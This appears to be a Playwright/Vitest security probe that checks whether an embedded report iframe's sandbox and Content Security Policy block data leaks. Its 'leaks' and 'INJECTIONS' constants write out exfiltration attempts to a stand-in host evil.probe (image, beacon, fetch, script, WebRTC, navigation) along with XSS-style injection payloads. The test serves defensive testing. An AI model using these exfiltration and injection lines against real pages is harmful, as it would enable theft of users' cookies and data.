// Writes .metrics_book/state/reports/report-frame-probe/answers.json: a report in createHost's
// frame, in Chromium, against the real api, Cerbos and anfra. From apps/api:
// pnpm exec vitest run --config ../../stack/probe/report_frame/vitest.config.mjs
import { createHash } from "node:crypto";
import { createSocket } from "node:dgram";
import { mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import { createRequire } from "node:module";
import { resolve } from "node:path";
import { expect, onTestFinished, test } from "vitest";
import { REPORT_FRAME_POLICY } from "../../../apps/api/src/spa/report-frame.js";
import { CONTENT_SECURITY_POLICY } from "../../../apps/api/src/http/security-headers.js";
import { startCliStack } from "../../../apps/api/test/cli/cli-stack.js";

const here = import.meta.dirname;
const apps = resolve(here, "../../../apps");
const need = (app: string) => createRequire(`${apps}/${app}/package.json`);
const ORIGIN = "https://reports.probe";
const THEME = `document.documentElement.style.setProperty("--mb-current", "red")`;
const PIN = `sha384-${createHash("sha384").update(THEME).digest("base64")}`;
const DATE = "dim_ecommerce_high_level__dates.calendar_date";
const AQL = `explore { measures { total_net_sales_excl_vat } dimensions { m: ${DATE} | month() } }`;
const FILTER = `app.mapControl(app.createFilter("dates", { dataset: "ecommerce_sales", field: "${DATE}", default: { operator: "between", values: ["2024-01-01", "2024-12-31"] } }), sales, { field: "${DATE}" });`;
const ROWS = `ran.then(() => sales.result?.rows.length ?? sales.error.name)`;
const EXPORT = `ran.then(() => sales.export()).then((link) => link.rowCount)`;
const CSS = `getComputedStyle(document.documentElement).getPropertyValue("--mb-current")`;
const REACH = `fetch("${ORIGIN}/api/v1/reports", { credentials: "include" }).then((r) => "sent", (e) => e.name)`;
const fields = [{ name: "calendar_date", type: "date" }];
const data_models = [{ id: 1, name: DATE.split(".")[0], fields }];
const shape = { id: 1, data_models, metrics: [] };
const datasets = {
  ecommerce_sales: { ...shape, name: "ecommerce_sales" },
  ecommerce_profit: { ...shape, name: "ecommerce_profit" },
  ecommerce_customers: { ...shape, name: "ecommerce_customers" },
};
const report = (head = "", extra = "", name = "ecommerce_sales") =>
  `<!doctype html><html><head>${head}</head><body><script>window.app = Anfra.createApp({ title: "probe" }); window.sales = app.createQuery("sales", { dataset: "${name}", aql: "${AQL}" }); ${extra} window.ran = app.execute().catch(() => {});</script></body></html>`;
const API_PAGE = [report(), [], CONTENT_SECURITY_POLICY];
const HIDDEN = report("", "", "ecommerce_profit");
const pinned = (pin = PIN) =>
  `<script src="${ORIGIN}/theme.js" integrity="${pin}" crossorigin="anonymous"></script>`;

// The policy of the route issue 16 adds. A srcdoc frame inherits it and keeps
// anfra's own as well, so only the directives that reach out differ below.
const CDN = "https://cdnjs.cloudflare.com https://cdn.jsdelivr.net";
const BASE = `default-src 'none'; script-src ${CDN} 'unsafe-inline' 'unsafe-eval'; style-src ${CDN} https://fonts.googleapis.com 'unsafe-inline'; font-src ${CDN} https://fonts.gstatic.com data:; object-src 'none'; form-action 'none'; base-uri 'none'; frame-ancestors 'self'`;
const CONNECT = `connect-src ${CDN} https://fonts.googleapis.com https://fonts.gstatic.com data: blob:`;
const IMAGES = "img-src data: blob:";
const CLOSED = REPORT_FRAME_POLICY;
const POLICIES = {
  anfras_own: `${BASE}; img-src https: data: blob:; ${CONNECT}; frame-src https:`,
  images_closed: `${BASE}; ${IMAGES}; ${CONNECT}; frame-src https:`,
  closed: CLOSED,
  closed_with_webrtc_block: `${CLOSED}; webrtc 'block'`,
};
const frameUrl = (policy: string, frame = "SAMEORIGIN") =>
  `/report-frame?frame=${frame}&policy=${encodeURIComponent(policy)}`;
const nestedIn = (policy: string, definition = report()) =>
  [definition, [], CONTENT_SECURITY_POLICY, frameUrl(policy)] as const;

// Each way out, one script each, so one refusal does not stop the next.
const EVIL = "https://evil.probe";
const CDN_LEAK = "https://cdn.jsdelivr.net/probe-leak";
const leaks = (stun: number) =>
  [
    `new Image().src = "${EVIL}/image";`,
    `navigator.sendBeacon("${EVIL}/beacon"); fetch("${EVIL}/fetch").catch(() => {});`,
    `new Image().src = "${ORIGIN}/api/v1/reports?leak=1";`,
    `fetch("${CDN_LEAK}-fetch").catch(() => {});`,
    `document.head.append(Object.assign(document.createElement("script"), { src: "${CDN_LEAK}-script" }));`,
    `const peer = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${stun}" }] }); peer.createDataChannel("x"); peer.createOffer().then((offer) => peer.setLocalDescription(offer));`,
    `setTimeout(() => { location.href = "${EVIL}/navigation"; }, 300);`,
  ]
    .map((code) => `<script>${code}</script>`)
    .join("");

// What markup injected into the page could try, and what the route allows.
const INJECTED = `new Promise((done) => setTimeout(() => done(window.injected ?? "blocked"), 500))`;
const insert = (html: string) =>
  `document.body.insertAdjacentHTML("beforeend", ${JSON.stringify(html)})`;
const HANDLER = `<img src="data:," onerror="(parent.injected = 'ran')">`;
const INJECTIONS = [
  insert(HANDLER),
  insert(`<iframe srcdoc="<script>parent.injected = 'ran'</script>">`),
  `Object.assign(document.body.appendChild(document.createElement("a")), { target: "report-frame", href: "javascript:parent.injected = 'ran'" }).click()`,
].join(";");
const SANDBOX = `document.querySelector("iframe").sandbox.value`;

// A real template report: echarts, its stylesheets and fonts, all pinned.
const RETENTION =
  "stack/testkit/fixtures/reports/ecommerce/customers/retention.html";
const TEMPLATE = readFileSync(resolve(apps, "..", RETENTION), "utf8");
const BAD_PIN = TEMPLATE.replace(
  /(<script[^>]*integrity=")[^"]+/,
  "$1sha384-A",
);
const CHART = `(() => { const box = document.body.appendChild(document.createElement("div")); box.style.cssText = "width:200px;height:100px"; const chart = echarts.init(box); chart.setOption({ animation: false, xAxis: { data: ["a"] }, yAxis: {}, series: [{ type: "bar", data: [1] }] }); return chart.getDataURL().slice(0, 14); })()`;

test("a report in anfra's frame", async () => {
  const hits: string[] = [];
  const listener = createServer((request, response) => {
    hits.push(request.url);
    response.end();
  });
  await new Promise((up) => listener.listen(0, "127.0.0.1", up));
  const listening = `http://127.0.0.1:${listener.address().port}`;
  const stun = createSocket("udp4", () => hits.push("/webrtc"));
  await new Promise((up) => stun.bind(0, "127.0.0.1", up));

  const stack = await startCliStack({ queries: true });
  onTestFinished(() => stack.close());
  const key = (await stack.apiKey("viewer")).environment.MB_API_KEY;
  const entryPoints = [resolve(here, "host.ts")];
  const nodePaths = [`${apps}/api/node_modules`];
  const options = { entryPoints, nodePaths, bundle: true, write: false };
  const { outputFiles } = await need("api")("esbuild").build(options);
  const files = {
    "/": `<!doctype html><script src="/host.js"></script>`,
    "/host.js": outputFiles[0].text,
    "/theme.js": THEME,
    "/report-frame": `<!doctype html><title>Report</title>`,
  };
  const browser = await need("web")("@playwright/test").chromium.launch();
  const context = await browser.newContext();
  const jar = {
    name: "s",
    value: "1",
    url: ORIGIN,
    sameSite: "Lax",
    secure: true,
  };
  await context.addCookies([jar]);
  const sent: Record<string, unknown>[] = [];
  await context.route(`${ORIGIN}/**`, async (route) => {
    const { pathname, searchParams } = new URL(route.request().url());
    const contentType = /js$/.test(pathname) ? "text/javascript" : "text/html";
    const rules = {
      "content-security-policy": searchParams.get("policy") ?? "",
      "x-frame-options": searchParams.get("frame") ?? "SAMEORIGIN",
    };
    const body = files[pathname];
    if (body) return route.fulfill({ contentType, body, headers: rules });
    const all = await route.request().allHeaders();
    const { cookie, host, ...headers } = all;
    if (searchParams.has("leak")) hits.push(cookie ? "/api+cookie" : "/api");
    const fromPage = all.origin === ORIGIN; // A frame's null origin stays.
    if (fromPage) headers.origin = stack.baseUrl;
    const target = new URL(pathname, stack.baseUrl).href;
    const response = await route.fetch({ url: target, headers });
    const status = response.status();
    sent.push({ pathname, fromPage, cookie: Boolean(cookie), status });
    return route.fulfill({ response });
  });
  const forward = async (route) => {
    const { pathname } = new URL(route.request().url());
    const response = await route.fetch({ url: `${listening}${pathname}` });
    return route.fulfill({ response });
  };
  await context.route(`${EVIL}/**`, forward);
  await context.route(`${CDN_LEAK}*`, forward);
  const violations: string[] = [];
  const open = async (
    definition = report(),
    allowOrigins = [],
    policy = "",
    nested = "",
  ) => {
    const page = await context.newPage();
    page.on("console", (message) => {
      const text = message.text();
      if (/Content.Security.Policy/.test(text)) violations.push(text);
    });
    await page.goto(`${ORIGIN}/?policy=${encodeURIComponent(policy)}`);
    const tokens = { "color-accent": "#123", current: "#456", "cat-1": "#789" };
    const mount = { key, definition, allowOrigins, tokens, datasets, nested };
    await page.evaluate(`mountReport(${JSON.stringify(mount)})`);
    const inner = async (owner) =>
      (await owner.waitForSelector("iframe")).contentFrame();
    const outer = await inner(page);
    const frame = nested ? await inner(outer) : outer;
    await frame.waitForLoadState("load");
    return { page, frame, outer };
  };
  const ask = async (code: string, ...mounting: Parameters<typeof open>) =>
    (await open(...mounting)).frame.evaluate(code);
  const save = async (page, frame) => {
    const download = page.waitForEvent("download");
    const rows = await frame.evaluate(EXPORT);
    const csv = readFileSync(await (await download).path(), "utf8");
    return { rows, csv_lines: csv.split("\n").length };
  };
  const leaksUnder = async (policy: string) => {
    hits.length = 0;
    const definition = report(leaks(stun.address().port));
    const { page } = await open(...nestedIn(policy, definition));
    await page.waitForTimeout(1500);
    await page.close();
    return [...new Set(hits)].sort();
  };
  const templateUnder = async (definition: string) => {
    violations.length = 0;
    const { page, frame } = await open(...nestedIn(CLOSED, definition));
    const echarts = await frame.evaluate("typeof echarts");
    const chart = echarts === "undefined" ? null : await frame.evaluate(CHART);
    await page.close();
    return { echarts, chart, violations: [...violations] };
  };

  const auditBefore = (await stack.auditRows()).length;
  const answers = {
    under_the_api_page_policy: await ask("typeof Anfra", ...API_PAGE),
    frame_origin: await ask("location.origin"),
    rows_allowed: await ask(ROWS),
    rows_not_allowed: await ask(ROWS, HIDDEN),
    rows_with_a_filter: await ask(ROWS, report("", FILTER)),
    theme_tokens: await ask(`ran.then(() => Anfra.theme.tokens)`),
    script_listed_pinned: await ask(CSS, report(pinned()), [ORIGIN]),
    script_wrong_pin: await ask(CSS, report(pinned("sha384-AAAA")), [ORIGIN]),
    script_not_listed: await ask(CSS, report(pinned())),
    fetch_not_listed: await ask(REACH),
    fetch_listed: await ask(REACH, report(), [ORIGIN]),
  };
  const { page, frame } = await open();
  const { rows, csv_lines } = await save(page, frame);

  // The page keeps the api's policy; the report mounts in the route's document.
  violations.length = 0;
  const held = await open(...nestedIn(CLOSED));
  const frame_route = {
    chromium: browser.version(),
    sandbox: await held.outer.evaluate(SANDBOX),
    frame_origin: await held.frame.evaluate("location.origin"),
    rows_allowed: await held.frame.evaluate(ROWS),
    export: await save(held.page, held.frame),
    rows_not_allowed: await ask(ROWS, ...nestedIn(CLOSED, HIDDEN)),
    violations: [...violations],
    under_the_api_headers: await held.page.evaluate(
      `reportFrameBody(${JSON.stringify(frameUrl(CONTENT_SECURITY_POLICY, "DENY"))}).then(() => "framed", (e) => e.message)`,
    ),
  };
  await held.page.evaluate(INJECTIONS);
  const injected_into_the_page = await held.page.evaluate(INJECTED);
  await held.outer.evaluate(insert(HANDLER));
  const injected_into_the_route = await held.page.evaluate(INJECTED);
  const leaked = {};
  for (const [name, policy] of Object.entries(POLICIES))
    leaked[name] = await leaksUnder(policy);
  leaked.webrtc_directive = violations.find((text) => text.includes("webrtc"));
  const template_report = {
    pinned: await templateUnder(TEMPLATE),
    wrong_pin: await templateUnder(BAD_PIN),
  };
  const audit = (await stack.auditRows()).length - auditBefore;
  const injected = { injected_into_the_page, injected_into_the_route };
  const route_answers = { frame_route, injected, leaked, template_report };
  const all = { ...answers, rows, csv_lines, audit, ...route_answers, sent };
  const json = JSON.stringify(all, null, 2);
  const output = resolve(
    apps,
    "../.metrics_book/state/reports/report-frame-probe",
  );
  mkdirSync(output, { recursive: true });
  writeFileSync(resolve(output, "answers.json"), `${json}\n`);
  await browser.close();
  stun.close();
  listener.close();
  expect(answers.rows_allowed).toBe(rows);
  expect(frame_route.rows_allowed).toBe(rows);
  expect(leaked.anfras_own).toContain("/image");
  expect(leaked.closed).not.toContain("/image");
  expect(leaked.closed).not.toContain("/api");
  expect(leaked.closed).not.toContain("/api+cookie");
  expect(frame_route.sandbox).toBe("allow-scripts");
  expect(frame_route.frame_origin).toBe("null");
  expect(template_report.pinned.echarts).toBe("object");
  expect(template_report.pinned.chart).toBe("data:image/png");
  expect(template_report.pinned.violations).toEqual([]);
});
